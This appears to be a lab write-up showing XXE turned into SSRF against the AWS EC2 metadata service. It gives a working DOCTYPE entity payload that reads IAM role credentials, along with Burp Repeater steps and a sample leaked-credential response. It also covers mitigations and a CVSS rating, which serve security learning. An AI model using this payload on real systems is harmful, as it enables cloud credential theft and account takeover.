# Title: Exploiting XXE to Perform SSRF Attacks

# **Description**

The same XML external entity mechanism that enables file retrieval can be redirected to make the **server issue HTTP requests** on the attacker's behalf. By setting the `SYSTEM` identifier to an `http://` URL instead of a `file://` path, the XML parser fetches the remote resource and substitutes its response body into the entity reference.

Because the request originates from the server itself, it bypasses network-level controls that would block a direct external request — the server has access to internal services, cloud metadata APIs, and backend systems unreachable from the public internet.

In this lab, the target is the AWS EC2 instance metadata endpoint at `169.254.169.254`, a link-local address accessible only from within the cloud instance. The endpoint exposes IAM role credentials, allowing an attacker who reads them to authenticate to AWS services as that role.

Attack chain:

```
Attacker XML  →  DOCTYPE: &xxe; = http://169.254.169.254/latest/meta-data/...
              →  Parser fetches URL  (server-side HTTP request)
              →  Cloud metadata service returns IAM credentials
              →  Credentials substituted into <productId>
              →  HTTP response reflects SecretAccessKey to attacker
```

# **Steps to Exploit**

1. Click **Check stock** on any product page and intercept the POST request in Burp Suite.
2. Send the request to Repeater.
3. Inject the following payload, setting the `SYSTEM` value to the cloud metadata endpoint. The path may need to be discovered incrementally (the lab exposes it via stepwise navigation):

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

4. Send the request. The server fetches the metadata URL and reflects the IAM credentials in the response body.

# **Proof of Concept**

**Injected request body:**

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>
<stockCheck>
  <productId>&xxe;</productId>
  <storeId>1</storeId>
</stockCheck>
```

**Expected response (IAM credentials exposed):**

```json
{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "wJalrXUtnFEMI...",
  "Token": "AQoXnyc...",
  "Expiration": "2099-01-01T00:00:00Z"
}
```

**Screenshot 1 – XML request in Burp Repeater with the SSRF URL in the DOCTYPE SYSTEM identifier:**

![XXE SSRF request](<images/Exploiting XXE to perform SSRF attacks.png>)

**Screenshot 2 – HTTP response exposing the IAM `SecretAccessKey` from the metadata service:**

![IAM credentials in response](<images/Exploiting XXE to perform SSRF attacks-1.png>)

# **Impact**

- Server-side request forgery via XXE grants access to any internal HTTP service reachable from the server.
- Disclosure of AWS IAM credentials enables authentication to cloud services (S3, EC2, RDS) as the compromised role.
- Enumeration of internal network topology, backend services, and cloud infrastructure.
- Potential for lateral movement from web application compromise to full cloud account takeover.
- The combination of XXE + SSRF + metadata service is a common attack chain in cloud-hosted applications.

# **Mitigation / Remediation**

1. Disable external entity processing and DOCTYPE declarations in the XML parser (same controls as for file retrieval XXE).
2. Restrict outbound network access from the web server — the application server should not be able to reach `169.254.169.254` or internal network ranges from its HTTP client.
3. If running on AWS, use IMDSv2 (requiring a `PUT` request with a session token before metadata can be read via `GET`) to prevent unauthenticated metadata access from SSRF.
4. Attach only the minimum IAM permissions required to the instance role. Limit blast radius if credentials are leaked.
5. Monitor for anomalous outbound HTTP connections from the web server process to internal/link-local addresses.

# **CVSS Score**

CVSS v3.1 Score: **9.1 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via a modified XML POST body |
| Attack Complexity | Low | Standard XXE payload; metadata endpoint is well-known |
| Privileges Required | None | Stock check is accessible to unauthenticated users |
| User Interaction | None | Entirely attacker-driven |
| Scope | Changed | The attack pivots from the web app into the cloud control plane (different security domain) |
| Confidentiality | High | IAM credentials expose the full cloud environment |
| Integrity | Low | Credentials can be used to modify cloud resources indirectly |
| Availability | None | No direct service disruption during the attack |
